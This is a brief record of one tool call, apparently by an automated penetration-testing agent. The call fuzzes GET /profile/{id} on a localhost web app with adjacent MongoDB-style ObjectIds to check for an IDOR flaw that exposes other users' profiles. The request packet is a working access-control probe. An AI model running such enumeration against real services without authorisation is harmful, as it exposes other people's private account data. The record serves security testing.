# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"基于本人 userId 枚举相邻 ObjectId 访问其他用户档案（IDOR）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":1200,"max-requests":4,"packet":"GET /profile/{{params(id)}} HTTP/1.1\r\nHost: 127.0.0.1:3000\r\n\r\n","variables":{"id":["6b0fb8c702d7756e206b3bfd","6b0fb8c702d7756e206b3bfc","6b0fb8c702d7756e206b3bfe","6b0fb8c702d7756e206b3bff"]}},"identifier":"idor_neighbor_ids"}
```

